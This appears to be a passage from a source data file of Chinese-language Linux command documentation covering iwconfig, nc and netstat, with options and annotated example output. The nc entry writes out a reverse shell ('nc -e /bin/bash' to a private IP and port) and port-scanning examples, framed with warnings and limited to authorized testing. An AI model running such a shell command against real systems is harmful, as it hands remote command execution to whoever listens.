- `sens S`：设置灵敏度阈值，即设备对弱信号、干扰等恶劣条件的敏感程度。正值被当作硬件原始值或百分比，负值被当作 dBm。现代网卡中它通常控制切换与漫游阈值，低于该信号水平时开始寻找更好的接入点；老式网卡中则控制判断信道忙的 defer 阈值和接收阈值。

- `rate R`（`bit`、`bitrates`）：设置比特率，单位是比特每秒。可加 k、M、G 后缀表示 10 的三次方、六次方、九次方倍；小于 1000 的值是和设备相关的索引。auto 启用自动速率模式，噪声大时可退到较低速率，多数网卡默认如此；fixed 回到固定速率。若指定速率后再附加 auto，驱动会使用不高于该值的所有速率。

- `rts[_threshold] RT`：设置 RTS/CTS 阈值，即触发请求发送握手的最小包大小。握手能确保在隐藏节点或节点密集环境下的信道空闲，但会增加开销；把阈值设到等于最大包大小相当于关闭该机制，也可用 auto、fixed 或 off。

- `frag[mentation_threshold] FT`：设置分片阈值，即最大分片大小。分片在高噪声环境中能减少错误代价，但通常增加开销；某些网卡还用它控制帧突发，可设为 auto、fixed 或 off。

- `enc E`（`key`、`encryption`）：操作加密密钥和安全模式。密钥可写成十六进制形式如 XXXX-XXXX-XXXX-XXXX，ASCII 字符串用 s: 前缀如 s:password；在密钥前后加 [index] 可设置非当前密钥而不切换活动密钥，只输入 [index] 则切换活动密钥。off 关闭加密，on 重新开启。安全模式 open 通常不使用认证，restricted 只接受加密会话；设置多个密钥需要多条 key 指令。

- `power P`：操作电源管理参数与模式。period 设置唤醒间隔，timeout 设置进入睡眠前的超时，saving 设置通用省电级别，可加 min、max 修饰；默认单位是秒，也可用 m 表示毫秒、u 表示微秒。off 关闭电源管理，on 开启。模式 all 接收所有包，unicast 只收单播丢弃组播广播，multicast 只收组播广播丢弃单播。

- `retry R`：设置 MAC 层重传行为。limit 指定最大重试次数，是无单位的绝对值；lifetime 指定重试的最长时间，默认秒，可用 m、u 表示毫秒微秒。可用 short、long、min、max 修饰边界，例如 802.11 中 min limit 指非 RTS/CTS 包的短重试上限。

- `modu[lation] M`：强制网卡只使用指定的一组调制方式，可用于修复互操作问题；可用调制取决于网卡和驱动，能用 iwlist modulation 查询，auto 让网卡自行选择最佳方式。

- `commit`：强制应用待生效的更改。有些网卡不会立即应用通过无线扩展做的修改，而是聚合起来或等接口启用时才应用，该命令强制提交所有待处理改动，通常不需要，调试时可能有用。''',
    examples: '''**查看无线接口状态**

不带参数运行，列出所有支持无线扩展的设备及其当前状态，这是最常用的一条命令。

```bash
iwconfig
```

输出（典型）：

```
wlan0     IEEE 802.11  ESSID:"MyHomeWiFi"
          Mode:Managed  Frequency:2.437 GHz  Access Point: 00:1A:2B:3C:4D:5E
          Bit Rate=65 Mb/s   Tx-Power=20 dBm
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:off
          Link Quality=70/70  Signal level=-40 dBm  Noise level=-95 dBm
          Rx invalid nwid:0  Rx invalid crypt:0  Rx invalid frag:0
          Tx excessive retries:0  Invalid misc:12  Missed beacon:0
```

逐字段解释：

- `wlan0` 是无线接口名，`IEEE 802.11` 表示该设备使用的 MAC 协议。
- `ESSID:"MyHomeWiFi"` 是当前所属的网络名，用来识别同一虚拟网络，双引号里是网络名字符串。
- `Mode:Managed` 是工作模式，这里为受管模式，表示连接到接入点；其他可能值有 Ad-Hoc、Master、Monitor 等。
- `Frequency:2.437 GHz` 是当前工作频率，对应 2.4GHz 频段的第 6 信道。
- `Access Point: 00:1A:2B:3C:4D:5E` 是当前关联接入点的 cell identity。若为全零 `00:00:00:00:00:00`，说明网卡没能关联上接入点，通常是配置有问题；ad-hoc 模式下这一字段显示为 Cell。
- `Bit Rate=65 Mb/s` 是当前比特率，值前的等号表示速率被固定为 65 Mb/s；若显示为 `Bit Rate:65 Mb/s` 这样的冒号形式，则表示处于自动模式，当前值可能随信号变化。
- `Tx-Power=20 dBm` 是发射功率，以 dBm 表示，换算关系是 P = 30 + 10·log(W)；设为以 mW 为后缀的值时会自动换算成 dBm。
- `Retry short limit:7` 是重试设置，这里是短重试上限为 7 次。
- `RTS thr:off` 和 `Fragment thr:off` 分别是 RTS/CTS 阈值和分片阈值，off 表示对应的阈值机制处于特定默认或关闭状态。
- `Power Management:off` 表示电源管理已关闭；开启时会显示 period、timeout、saving 以及 all、unicast、multicast 等模式信息。开启省电可能降低响应性，排障时通常先关闭。
- `Link Quality=70/70` 是链路总体质量，分子是当前值、分母是最大值；它综合了误码率、信号质量等因素，完全依赖驱动和硬件，不同设备之间不能直接比较。
- `Signal level=-40 dBm` 是接收信号强度，即 RSSI，数值越接近 0 表示信号越强，-40 dBm 属于很强的信号。单位可能是 dBm 也可能是驱动自定义单位。
- `Noise level=-95 dBm` 是背景噪声水平，越负表示噪声越小；结合信号强度可估算信噪比。是否显示这一项取决于驱动，有些设备不会输出该字段。
- `Rx invalid nwid:0` 是收到但 NWID 或 ESSID 不符的包数，非零可能意味着附近有同频的其他网络或配置不匹配。
- `Rx invalid crypt:0` 是硬件无法解密的包数，非零通常说明加密设置不一致。
- `Rx invalid frag:0` 是分片重组失败的包数，非零往往意味着分片丢失。
- `Tx excessive retries:0` 是多次重试仍发送失败的包数，非零说明链路质量差或对端有问题。
- `Invalid misc:12` 是其他与无线操作相关的丢包数。
- `Missed beacon:0` 是漏收的周期性信标数，持续增长通常表示网卡已移出接入点覆盖范围。

**只查看指定的无线接口**

系统是单无线网卡时差别不大，但有多块无线设备时，指定接口名能只看目标设备。

```bash
iwconfig wlan0
```

输出只包含 wlan0 那一段，字段含义与上一示例完全相同。

**设置网络名 ESSID**

连接到某个无线网络时，第一步通常是设置正确的 ESSID。

```bash
sudo iwconfig wlan0 essid "MyHomeWiFi"
```

设置后用 iwconfig wlan0 确认 ESSID 字段变成 MyHomeWiFi。如果网络名本身含空格，必须用引号包住；ESSID 区分大小写，大小写写错会导致连不上。

**关闭 ESSID 检查**

部分网卡支持忽略 ESSID 进入混杂状态，用于探测或调试。

```bash
sudo iwconfig wlan0 essid any
sudo iwconfig wlan0 essid off
```

any 让网卡接受任意网络的 ESSID，off 的含义类似。用 on 可重新开启检查。不是所有驱动都支持这些特殊值，不支持时会报错。

**设置工作模式**

把无线网卡设为受管模式以连接日常无线路由器，或设为监听模式抓取无线帧。

```bash
sudo iwconfig wlan0 mode Managed
sudo iwconfig wlan0 mode Monitor
```

第一条设置受管模式，第二条设置监听模式。设置后可用 iwconfig wlan0 查看 Mode 字段是否已改变；监听模式常用于无线安全分析，普通上网用 Managed 即可。

**设置工作信道**

在 ad-hoc 网络或作为接入点时，常常需要手工指定信道。

```bash
sudo iwconfig wlan0 channel 6
```

这条把 wlan0 设到第 6 信道，也可用频率写法 `sudo iwconfig wlan0 freq 2.437G` 达到同样目的。在 Managed 模式下信道由接入点决定，驱动往往会拒绝该设置；可用 iwlist 查看当前信道和可用信道。

**指定要关联的接入点**

当周围有多个同名网络时，强制关联到指定 MAC 的接入点可以避免连错。

```bash
sudo iwconfig wlan0 ap 00:1A:2B:3C:4D:5E
```

设置后查看 Access Point 字段应显示该地址。如果信号太差，驱动可能自动回到自动关联模式；用 ap off 恢复自动模式，用 ap any 强制重新关联当前最佳接入点。

**调整传输速率**

在信号嘈杂的环境里，把速率固定到较低值有时反而更稳定。

```bash
sudo iwconfig wlan0 rate 11M
sudo iwconfig wlan0 rate auto
```

第一条把速率固定为 11 Mb/s，第二条恢复自动速率模式。自动模式下网卡会根据信号好坏在支持的速率间切换，一般是更稳妥的默认选择。

**设置发射功率**

有些网卡允许调整发射功率，降低功率可以减少干扰和耗电。

```bash
sudo iwconfig wlan0 txpower 10
```

这条把发射功率设为 10 dBm；也可用 mW 后缀写成功率值，工具会自动换算成 dBm。并非所有驱动都支持修改发射功率，且受法规限制不能随意调高。

**设置电源管理**

开启省电能延长笔记本续航，但在信号弱时可能造成丢包或延迟升高。

```bash
sudo iwconfig wlan0 power on
sudo iwconfig wlan0 power timeout 100
```

第一条开启电源管理，第二条设置进入睡眠前的超时为 100 秒。排障无线不稳定问题时，常尝试用 power off 关闭省电来排除干扰因素。

**设置重传策略**

调整 MAC 层的重试上限可以影响弱信号下的连接韧性。

```bash
sudo iwconfig wlan0 retry limit 15
```

这条把最大重试次数设为 15 次。也可用 lifetime 指定重试的最长时间，或用 short、long、min、max 修饰边界；具体支持情况依驱动而定。

**设置灵敏度阈值**

在高密度无线环境中，调整漫游阈值可以让网卡更早切换到信号更好的接入点。

```bash
sudo iwconfig wlan0 sens -80
```

负值被解释为 dBm，这里设为 -80 dBm。现代网卡中该值通常控制切换阈值，老式网卡中则与判断信道忙的阈值相关；设置不当会导致频繁切换或迟迟不切换。

**设置网卡昵称**

部分无线工具会显示本站的昵称，它不影响实际联网。

```bash
sudo iwconfig wlan0 nick "my-laptop"
```

设置后有些诊断工具会显示这个昵称，但 MAC、IP 等协议并不使用它，因此对连通性没有影响。

**设置加密密钥**

连接使用 WEP 加密的老式网络时需要设置密钥，现代 WPA 网络一般由 wpa_supplicant 等工具处理。

```bash
sudo iwconfig wlan0 key s:mypassword
sudo iwconfig wlan0 key off
```

第一条用 s: 前缀把 ASCII 字符串设为密钥，第二条关闭加密。密钥也可写成十六进制形式；设置多个密钥需要多条 key 指令，并可用 [index] 指定密钥索引。

**强制应用挂起的更改**

某些网卡不会立即应用无线参数的修改，聚合后等接口启用时才生效。

```bash
sudo iwconfig wlan0 commit
```

这条强制提交所有待生效的修改，通常用于调试。多数情况下驱动会立即应用更改，无需执行此命令。

**查看帮助与版本**

用 --help 和 --version 快速查看支持的参数和当前工具版本。

```bash
iwconfig --help
iwconfig --version
```

第一条列出简要的参数说明，第二条打印版本号，便于确认环境里安装的是哪个版本。

**注意工具的定位与临时性**

iwconfig 依靠内核的无线扩展机制工作，所做的是临时修改，重启之后不再保留。

```bash
iwconfig wlan0
sudo systemctl restart NetworkManager
iwconfig wlan0
```

重启网络服务后，之前用 iwconfig 设置的 ESSID、信道等往往会被配置文件或管理工具覆盖。要永久保存无线配置，应写进 wpa_supplicant、NetworkManager 或发行版的网络配置文件。

需要说明的是，iwconfig 属于较早的无线工具集，它依赖的无线扩展机制如今已被更现代的 nl80211 接口取代，对应的替代工具是 iw。新内核中无线扩展正逐步被淘汰，很多新驱动只支持 nl80211，此时 iwconfig 基本无法发挥作用。不过在大量旧系统、嵌入式设备和现存脚本中它依然广泛存在，理解它的输出与用法仍有现实价值；扫描热点、查看能力等更完整的查询通常要配合同一工具集的 iwlist 完成。''',
  ),
  LinuxCommand(
    name: 'nc',
    category: CategoryId.network,
    function: '通过 TCP 或 UDP 收发数据的网络瑞士军刀',
    basicUsage: '''```bash
nc [选项] [目标主机] [端口]
```

nc 也叫 netcat，被称为网络界的瑞士军刀，因为它几乎能用在任何涉及 TCP 或 UDP 的场合。它最基本的能力有两个：作为客户端主动连到某台主机的某个端口，或者作为服务端监听本地端口等待别人连进来。一旦连接建立，你在这一端敲的每个字都会送到那一端，那一端发来的每个字也会显示在这一端，nc 自己几乎不加工数据，只做透明的搬运。

正因为这种"原始管道"的特性，nc 的用途非常广。你可以用它快速测试某个端口是否开放，可以对一段端口做扫描，可以把一个文件从一个机器传到另一个机器，可以连上 Web、SMTP 等服务手工敲入协议命令来看它返回什么，还可以临时搭一个监听端做调试。结束时按 Ctrl+D 表示输入结束，连接通常会随之关闭。

使用 nc 监听端口时要格外小心安全。它不提供任何身份认证，也不加密传输，任何人只要能连上监听端口就能收发数据；更危险的是与 -e、-c 这类执行选项配合时，等于把本机的命令执行能力暴露给连接方，这正是所谓的反向 shell 或绑定 shell 风险。除非在完全受控、已获授权的环境里做测试，否则不要把带有执行能力的 nc 监听端暴露在网络上。''',
    options: '''- `-l`：监听模式，等待外部连接进来，而不是主动连接别人。它是搭建临时服务端、做文件接收和调试的基础；注意它不能和 -p、-s、-z 同时使用，例如 nc -l 1234 表示在本机 1234 端口监听。

- `-p 端口`：指定连接使用的本地源端口。在需要固定出口端口、或测试防火墙是否放行特定源端口时使用，例如 nc -p 31337 host 80，但能否使用受权限和端口占用限制。

- `-s 地址`：指定使用的本地源 IP 地址。多网卡主机上用来决定从哪个接口发包，例如 nc -s 192.168.1.100 host 80；它不能和 -l 同时使用。

- `-u`：使用 UDP 而不是默认的 TCP。例如 nc -u host 53 用来向 DNS 服务发 UDP 报文；注意 UDP 无连接，扫描时 -uz 几乎总会报告"成功"，结果不可作为端口开放的可靠依据。

- `-v`：输出详细诊断信息，例如连接是否建立、解析到什么地址。用两次 -vv 可以得到更详细的内容；做端口扫描时几乎总要配合它，否则看不到结果。

- `-w 秒数`：设置连接和空闲超时，超时后自动断开。例如 nc -w 5 host 80 表示 5 秒内连不上或没有数据就退出；它对 -l 监听通常不起作用，监听端会一直等。

- `-z`：零 I/O 扫描模式，只尝试建立连接而不发送任何数据，用来判断端口是否开放。必须配合 -v 才能看到输出，且不能和 -l 一起用，例如 nc -zv host 20-30。

- `-k`：在客户端断开后继续保持监听，接受多个连接。它必须和 -l 一起用，适合要做多次传输或长期提供服务的场景，例如 nc -lk 1234。

- `-q 秒数`：当标准输入读到文件结束符后再等待指定秒数才关闭连接。负数表示一直等待；例如 nc -q 2 host 80 在输入结束后还会保留连接 2 秒，便于读取对端最后的响应。

- `-e 命令`：连接建立后执行指定的程序，并把它的输入输出接到网络上。命令通常要写完整路径，例如 nc -e /bin/bash 192.168.1.5 4444 就是把本机的 shell 交给远端控制，这正是反向 shell 的典型形式，风险极高。许多发行版的 OpenBSD 版 nc 出于安全考虑并不提供该选项，仅在明确授权的安全测试中才应考虑使用。

- `-c 命令`：连接建立后通过 /bin/sh 执行指定的命令字符串，功能与 -e 类似但会经过 shell 解释，可以使用环境变量等 shell 特性。这是 ncat 等实现提供的选项，同样属于高风险能力，必须谨慎使用。

- `-n`：不做任何 DNS 或服务名解析，地址和端口都以数字形式处理。能避免 DNS 故障或延迟带来的干扰，例如 nc -nvz 192.168.1.1 80。

- `-P 用户名`：向需要认证的代理服务器提供用户名。目前主要对 HTTP CONNECT 代理有效，通常和 -X、-x 配合使用，例如 nc -X connect -x proxy:3128 -P alice host 80。

- `-X 协议`：指定与代理服务器通信使用的协议，常见取值有 4（SOCKS4）、5（SOCKS5）和 connect（HTTP CONNECT）。它要和 -x 指定的代理地址搭配使用，例如 nc -x 10.0.0.1:1080 -X 5 host 80。

- `-5`：部分 netcat 实现提供的快捷开关，等价于选择 SOCKS5 代理协议，也就是 -X 5 的效果。由于不同实现的参数集合并不完全一致，使用前最好用 nc -h 确认当前版本是否支持。

- `-4`：强制使用 IPv4 地址解析和连接，例如 nc -4 host 80。

- `-6`：强制使用 IPv6 地址解析和连接，例如 nc -6 host 80，要求本机与目标具备 IPv6 连通性。''',
    examples: '''**建立最基本的 TCP 连接**

一端监听、另一端连接，就能得到一条双向对话通道。

先在终端一启动监听：

```bash
nc -l 1234
```

再在终端二发起连接：

```bash
nc 127.0.0.1 1234
```

在终端二输入 hello 回车，输出：

```
（终端一）
hello
```

两端输入的内容会出现在对方屏幕上，形成简单聊天；在任一端按 Ctrl+D 结束输入，连接随之关闭，nc 退出。

**测试单个端口是否开放**

用 -v 查看连接结果，是最常用的端口连通性检查。

```bash
nc -vz 192.168.1.10 80
```

输出（端口开放）：

```
Connection to 192.168.1.10 80 port [tcp/http] succeeded!
```

输出（端口关闭）：

```
nc: connect to 192.168.1.10 port 80 (tcp) failed: Connection refused
```

succeeded 表示端口开放并可连接，Connection refused 表示主机可达但该端口无人监听或被拒绝。

**扫描一段端口**

-z 配合 -v 可以扫描端口范围，快速找出开放的服务。

```bash
nc -zv 192.168.1.10 20-30
```

输出：

```
Connection to 192.168.1.10 22 port [tcp/ssh] succeeded!
nc: connect to 192.168.1.10 port 20 (tcp) failed: Connection refused
nc: connect to 192.168.1.10 port 21 (tcp) failed: Connection refused
nc: connect to 192.168.1.10 port 23 (tcp) failed: Connection refused
```

只有 22 端口成功，通常对应 SSH 服务，其余端口被拒绝；端口范围按从小到大的顺序扫描。

**使用 UDP 探测**

用 -u 切换到 UDP 模式，常用于测试 UDP 服务。

```bash
nc -uvz 192.168.1.10 53
```

输出：

```
Connection to 192.168.1.10 53 port [udp/domain] succeeded!
```

要特别注意 UDP 无连接，-uz 几乎总会报告 succeeded，它只能说明报文发出去了，不能证明对端真的在处理；可靠判断需要配合抓包或看服务响应。

**搭建监听端接收数据**

-l 让 nc 变成临时服务端，等待别人连接并接收数据。

```bash
nc -l 1234
```

输出：

```
Listening on 0.0.0.0 1234
```

有客户端连上后不会额外提示，收到什么就原样打印什么；这是文件传输和调试的基础。

**保持监听接受多个连接**

-k 让监听端在客户端断开后继续等待下一个连接。

```bash
nc -lk 1234
```

输出：

```
Listening on 0.0.0.0 1234
```

第一个客户端断开后 nc 不退出，仍然接受新的连接，适合需要连续多次传输的场合；它必须和 -l 一起使用。

**传输文件**

接收端把输出重定向到文件，发送端把文件作为输入，就能完成一次传输。

先在接收端监听并把输出写入文件：

```bash
nc -l 1234 > received.txt
```

再在发送端把文件作为输入发过去：

```bash
nc 192.168.1.10 1234 < data.txt
```

传输完成后连接自动关闭，输出：

```
（无屏幕输出，文件已写入）
```

可用 ls -l received.txt 或 md5sum 对比校验文件是否完整到达；传输明文且不校验身份，敏感数据应改用 scp 或 ssh。

**手工发送 HTTP 请求**

连上 Web 端口后直接敲入协议命令，观察服务器原始响应。

```bash
printf "GET / HTTP/1.0\\r\\n\\r\\n" | nc www.example.com 80
```

输出（节选）：

```
HTTP/1.0 200 OK
Content-Type: text/html
Content-Length: 1256
Server: ECS (sjc/4E74)

<!doctype html>
<html>...
```

第一行是状态码，后面是响应头，空行之后是网页正文；这种方式能绕开浏览器，直接看到服务返回的确切内容。

**指定源端口**

用 -p 固定连接的本地端口。

```bash
nc -p 31337 -w 5 192.168.1.10 80
```

输出：

```
Connection to 192.168.1.10 80 port [tcp/http] succeeded!
```

输出看不出源端口变化，可在对端用 netstat 或抓包确认连接确实来自 31337 端口。

**指定源地址**

多网卡主机上用 -s 选择发包接口。

```bash
nc -s 192.168.1.100 192.168.1.10 80
```

输出：

```
Connection to 192.168.1.10 80 port [tcp/http] succeeded!
```

连接会从 192.168.1.100 这个地址发出，便于验证特定网络出口的连通性。

**设置连接超时**

-w 限制等待时间，避免脚本卡死。

```bash
nc -w 3 -zv 192.168.1.99 80
```

输出（超时）：

```
nc: connect to 192.168.1.99 port 80 (tcp) failed: Operation timed out
```

3 秒内没连上就放弃，常见于主机不可达或报文被防火墙静默丢弃的情形。

**延迟关闭连接**

-q 让 nc 在输入结束后多等一会儿，读取对端剩余响应。

```bash
printf "QUIT\\r\\n" | nc -q 2 mail.example.com 25
```

输出：

```
220 mail.example.com ESMTP Postfix
221 2.0.0 Bye
```

发送 QUIT 后仍等待 2 秒，因而能收到服务器返回的 221 告别信息；若不加 -q，可能还没读到响应连接就关了。

**禁止域名解析**

-n 让输出只显示数字，连接更快。

```bash
nc -nvz 8.8.8.8 53
```

输出：

```
Connection to 8.8.8.8 53 port [tcp/domain] succeeded!
```

地址和端口全部以数字处理，不会因 DNS 解析失败或缓慢而卡住。

**通过 SOCKS5 代理连接**

-X 指定代理协议、-x 指定代理地址，连接到被代理的目标。

```bash
nc -X 5 -x 10.0.0.1:1080 www.example.com 80
```

输出：

```
（无额外提示，连接建立后进入数据收发状态）
```

这里 5 代表 SOCKS5 代理；在支持 -5 快捷开关的实现里，也可写成 nc -5 -x 10.0.0.1:1080 www.example.com 80。若代理需要认证，可再加 -P 用户名。

**通过 HTTP CONNECT 代理并认证**

-X connect 使用 HTTP 代理，-P 提供用户名。

```bash
nc -X connect -x proxy.example.com:3128 -P alice www.example.com 80
```

输出：

```
（连接建立后进入数据收发状态）
```

代理负责把连接转发到目标；认证是否成功取决于代理配置，失败时通常会有相应的错误信息。

**强制使用指定 IP 版本**

-4 与 -6 分别约束连接的地址族。

```bash
nc -4 -vz www.example.com 80
nc -6 -vz ipv6.google.com 80
```

输出：

```
Connection to www.example.com 80 port [tcp/http] succeeded!
Connection to ipv6.google.com 80 port [tcp/http] succeeded!
```

第一条走 IPv4，第二条走 IPv6；后者在本机没有 IPv6 连通性时会失败。

**执行程序的风险示例（仅用于授权测试）**

-e 或 -c 会在连接后把程序接到网络上，是反向 shell 的基础，必须高度警惕。

控制端先在 4444 端口监听：

```bash
nc -l 4444
```

被控端再把 shell 交出去（仅限已授权的安全测试）：

```bash
nc -e /bin/bash 192.168.1.5 4444
```

输出（控制端）：

```
（连接建立后出现 shell 提示符，可执行目标机上的命令）
```

这意味着任何能连上监听端口的人都获得了目标机的 shell 权限，危害极大。多数现代发行版的 nc 已移除 -e 以保护用户，ncat 也提供了 -c 等替代选项；除非在明确授权的渗透测试或教学环境中，否则绝不应使用，更不要把这类监听端暴露在网络上。''',
  ),
  LinuxCommand(
    name: 'netstat',
    category: CategoryId.network,
    function: '查看网络连接路由表和接口统计信息',
    basicUsage: '''```bash
netstat [选项]
```

netstat 是一个综合性的网络状态查看工具，能打印正在建立的网络连接、内核路由表、网络接口的收发统计、每种协议的汇总数据、伪装连接以及组播成员关系。不带参数运行时，它列出当前所有已打开的连接套接字，涵盖系统配置的各种地址族；默认会省略处于监听状态的套接字，想看监听端口必须加上 -l 或 -a。

这类命令有一组常用的"开关式"选项，可以按需组合。-t 只看 TCP，-u 只看 UDP，-l 只看监听中的套接字，-a 同时显示监听和非监听的，-n 用数字显示地址和端口而不做名称解析，-p 把连接对应到具体的进程 PID 和程序名。把这些组合起来，例如 netstat -tulnp，就能一次性列出所有正在监听的 TCP 和 UDP 端口及其对应进程，这是排查"端口被谁占用"最常用的写法。

查看连接之外，netstat 还有几种独立的工作模式。-s 输出每种协议的 SNMP 汇总统计，如 TCP 主动打开、被动打开、重传次数等，适合从宏观上判断协议层是否有异常；-r 显示内核路由表，效果与 route -e 相同；-i 显示各网络接口的收发包与错误计数，与 ifconfig -s 的输出一致；-g 显示 IPv4 和 IPv6 的组播组成员关系；-M 列出被伪装（NAT）的连接；-c 让选定的信息每秒持续刷新一次，相当于动态监控。

输出里 State 一列对 TCP 连接尤其重要，它反映连接处于生命周期的哪个阶段，LISTEN 表示正在等待接入，ESTABLISHED 表示连接已建立可传数据，TIME_WAIT 和 CLOSE_WAIT 则分别对应主动关闭和被动关闭后的等待状态。大量连接长期停留在某个状态，往往提示应用层或网络存在问题。查看其他用户进程的 PID 与程序名需要足够权限，没有权限或套接字属于内核时会显示为连字符。此外，-n 能避免因 DNS 反查造成的延迟，在连接很多时尤其明显。''',
    options: '''显示模式（决定显示哪类信息）：

- （无参数）：默认显示所有已打开的套接字，监听状态的套接字除外。

- `-r`、`--route`：显示内核路由表，输出与 route -e 相同。

- `-g`、`--groups`：显示 IPv4 和 IPv6 的组播组成员信息。

- `-i`、`--interfaces`：显示所有网络接口及其收发错误计数表；不加 -e 时与 ifconfig -s 输出相同，加 -e 则显示详细列表。

- `-M`、`--masquerade`：显示被伪装（NAT）的连接列表。

- `-s`、`--statistics`：显示每种协议的汇总统计信息，可配合 -t、-u 等只显示特定协议。

- `-V`、`--version`：显示版本信息。

- `-h`、`--help`：显示帮助信息。

连接显示选项：

- `-a`、`--all`：显示监听和非监听两类的套接字；与 -i 一起用时，还会显示没有启用的接口。

- `-t`、`--tcp`：只显示 TCP 协议的连接。

- `-u`、`--udp`：只显示 UDP 协议的连接。

- `-U`、`--udplite`：只显示 UDPLite 协议的连接。

- `-S`、`--sctp`：只显示 SCTP 协议的连接。

- `-w`、`--raw`：只显示 raw 原始套接字。

- `-l`、`--listening`：只显示处于监听状态的套接字，这些套接字默认不会输出。

- `-n`、`--numeric`：以数字形式显示地址、端口和用户，不做名称解析，能显著加快输出。

- `--numeric-hosts`：只把主机地址显示为数字，不影响端口和用户的名称解析。

- `--numeric-ports`：只把端口显示为数字，不影响主机和用户的名称解析。

- `--numeric-users`：只把用户显示为数字 UID，不影响主机和端口的解析。

- `-N`、`--symbolic`：与 -n 相反，显示符号化的主机名、端口服务名和用户名。

- `-p`、`--program`：显示每个套接字所属进程的 PID 和程序名；查看不属于自己的进程需要管理员权限，内核持有的套接字或权限不足时显示为连字符。

- `-e`、`--extend`：显示扩展信息，如用户 UID 和 inode；写两次 -ee 可得到最详细的信息。

- `-o`、`--timers`：显示与网络定时器相关的信息，格式如 timer(保持时间/重传次数/状态)。

- `-v`、`--verbose`：详细模式，输出正在执行的动作说明，尤其是未配置地址族的相关信息。

- `-c`、`--continuous`：每秒持续输出选定的信息，用于动态观察变化，按 Ctrl+C 结束。

- `-W`、`--wide`：不截断地址的显示，按实际需要加宽输出，避免长地址被省略。

- `-F`：从 FIB（转发信息库）读取路由信息，这是默认行为。

- `-C`：从路由缓存读取路由信息；Linux 3.6 之后内核已不再提供路由缓存。

地址族与协议选项：

- `-4`、`--inet`：只显示 IPv4 相关连接。

- `-6`、`--inet6`：只显示 IPv6 相关连接。

- `-x`、`--unix`：只显示 Unix 域套接字。

- `-A <协议族>`、`--protocol=<协议族>`：指定要显示的地址族，可用逗号分隔多个值，如 inet、inet6、unix、ipx、ax25、netrom、ddp、bluetooth 等，作用等同于 -4、-6、-x 等选项。''',
    examples: '''**查看所有已打开的连接**

不带参数运行，列出所有地址族中已打开的套接字，默认不含监听中的。

```bash
netstat
```

输出分为 Active Internet connections 和 Active UNIX domain sockets 两大部分，分别列出网络套接字和 Unix 域套接字。因为默认隐藏监听套接字，只看这个输出可能会漏掉服务端的端口。

**查看所有监听端口及对应进程**

这是排查端口占用最常用的组合：-t 只看 TCP，-u 包含 UDP，-l 只看监听，-n 用数字显示，-p 显示进程。

```bash
netstat -tulnp
```

输出（典型）：

```
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      1234/sshd
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      2345/mysqld
tcp6       0      0 :::80                   :::*                    LISTEN      3456/nginx: master
udp        0      0 0.0.0.0:68              0.0.0.0:*                           789/dhclient
udp6       0      0 :::5353                 :::*                                890/avahi-daemon
```

逐字段解释：

- `Proto` 是套接字使用的协议，tcp 表示 IPv4 的 TCP，tcp6 表示 IPv6 的 TCP，udp 和 udp6 类似。
- `Recv-Q` 在连接建立状态下表示尚未被应用程序取走的数据字节数；在监听状态下，Linux 2.6.18 之后表示当前 accept 队列的长度，也就是等待接受的连接数。
- `Send-Q` 在连接建立状态下表示尚未被对端确认的数据字节数；在监听状态下表示 SYN backlog 的最大长度。
- `Local Address` 是本机一端的地址和端口，`0.0.0.0:22` 表示在本机所有 IPv4 地址的 22 端口监听，`127.0.0.1:3306` 表示只在本地回环地址监听，`:::80` 是 IPv6 的写法，表示在所有 IPv6 地址上监听 80 端口。
- `Foreign Address` 是远端一端的地址和端口，监听套接字上显示 `0.0.0.0:*` 或 `:::*`，表示尚未与任何远端建立连接。
- `State` 是套接字状态，监听套接字上是 LISTEN；UDP 没有连接状态，这一列为空。
- `PID/Program name` 是占用该端口的进程号和程序名，由 -p 产生；如果查看到的是连字符，说明没有权限查看该进程或该套接字属于内核，需要管理员权限重跑。

**以数字形式查看全部连接**

-a 同时显示监听和非监听，-n 直接用数字显示地址和端口，避免名称解析带来的延迟和歧义。

```bash
netstat -an
```

输出（典型）：

```
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN
tcp        0      0 192.168.1.10:22         192.168.1.20:54321      ESTABLISHED
tcp        0      0 192.168.1.10:22         192.168.1.20:54320      TIME_WAIT
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN
udp        0      0 0.0.0.0:68              0.0.0.0:*
Active UNIX domain sockets (servers and established)
Proto RefCnt Flags       Type       State         I-Node   Path
unix  2      [ ACC ]     STREAM     LISTENING     12345    /run/dbus/system_bus_socket
unix  3      [ ]         STREAM     CONNECTED     23456    /tmp/.X11-unix/X0
```

逐字段解释：

- `Proto`、`Recv-Q`、`Send-Q`、`Local Address`、`Foreign Address` 的含义与上一示例相同。
- `State` 这一列在 TCP 上反映连接状态。这里的 `ESTABLISHED` 表示连接已经建立、双方可以正常传输数据；`TIME_WAIT` 表示本机主动关闭连接后正在等待，以确保最后的确认报文送达网络中、旧连接的重复包不会干扰新连接，通常会停留几十秒到几分钟，大量 TIME_WAIT 多见于高并发短连接场景，一般属正常现象；`LISTEN` 表示正在等待外部接入。
- Unix 域套接字部分中，`RefCnt` 是引用该套接字的进程数，`Flags` 中 ACC 表示正在接受连接，`Type` 是套接字类型如 STREAM 或 DGRAM，`State` 有 LISTENING、CONNECTED 等，`I-Node` 是对应的 inode 编号，`Path` 是该套接字绑定的文件路径。

其他常见的 TCP 状态还包括 SYN_SENT（主动发起连接、等待对方响应）、SYN_RECV（收到连接请求、等待确认）、FIN_WAIT1 和 FIN_WAIT2（本机已关闭、等待对端关闭）、CLOSE_WAIT（对端已关闭、等待本机应用程序关闭，大量堆积通常意味着程序没有正确关闭连接）、LAST_ACK（等待对端对关闭的确认）、CLOSING（双方都已关闭但还有数据待送达）、CLOSE（未使用）和 UNKNOWN（状态未知）。

**只看监听中的 TCP 端口**

-t 限定 TCP，-l 限定监听，-n 数字显示，比 -tulnp 更聚焦。

```bash
netstat -tln
```

输出只包含 tcp 和 tcp6 的 LISTEN 行，不会混入 UDP 和已建立的连接，检查某个服务端口是否起来时很直观。

**查看所有 TCP 连接**

-at 组合表示显示所有 TCP 套接字，包括监听和已建立的。

```bash
netstat -at
```

输出中 State 列会同时出现 LISTEN、ESTABLISHED、TIME_WAIT 等多种状态，是观察 TCP 连接全貌的常用方式。

**查看 UDP 连接**

-u 只显示 UDP 套接字。

```bash
netstat -au
```

